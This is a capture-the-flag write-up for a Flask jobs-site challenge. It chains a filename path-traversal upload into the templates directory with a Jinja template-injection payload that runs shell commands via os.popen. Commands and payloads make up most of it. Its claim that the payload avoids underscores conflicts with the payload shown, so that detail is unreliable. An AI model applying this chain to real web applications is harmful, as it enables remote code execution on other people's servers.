![cover](images/ntikuma/cover.jpg)

## Overview

Ntikuma Codes is a web challenge worth 15 points. A jobs site with a CV upload. The upload handler strips leading dots and slashes from the filename but leaves interior path components alone. The render endpoint takes a section parameter and serves templates/SECTION.html through Jinja, unsandboxed.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.104.74
PORT     STATE SERVICE
13948/tcp open  unknown
$ curl -s http://10.10.104.74:13948/ | grep -o "<title>[^<]*"
$ # Flask/Werkzeug 3.1.9, python 3.11. Only two routes: GET / (?section=) and POST /upload (field cv)
$ curl -s "http://10.10.104.74:13948/?section=admin"
SECTION_NOT_FOUND ... restricted or does not exist
```

The section parameter is whitelisted to home, services, about and careers, everything else 404s with a reflected message, and the upload endpoint has no magic, extension or content checks. The upload response is a directory existence oracle: a success flash means the target subdirectory exists, a danger flash means it does not.

## Foothold: upload traversal into the template directory

The two behaviors chain. The oracle walks out the filesystem layout from the uploads directory and finds a real subdirectory, images. A filename that routes through that subdirectory and back out lands anywhere in the app tree:

```bash
images/../../templates/pwn.html
```

/app/uploads/images/../../templates/pwn.html resolves to /app/templates/pwn.html. The MIME allowlist only inspects the declared content type, so the file body can be anything. Now the file we control is a Jinja template, and the section parameter renders it:

```bash
$ curl -F 'cv=@pwn.html;type=application/pdf' -F 'filename=images/../../templates/pwn.html' http://10.10.104.74:13948/upload
Application submitted successfully!
$ curl 'http://10.10.104.74:13948/?section=pwn'
```

## Exploitation: the SSTI payload

The template body is the payload, and the cycler trick gives os.popen without needing an underscore in the source:

```bash
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
```

```bash
nestcon{ntikumacodes_9b45a128d7b2}
```

Operational note: the instance was flaky during the run, with intermittent danger flashes and latency, so every probe was retried up to four times before a verdict was trusted. The upload directory itself is never served, only the templates are reachable through the render endpoint, which is why the traversal into templates is the whole game.
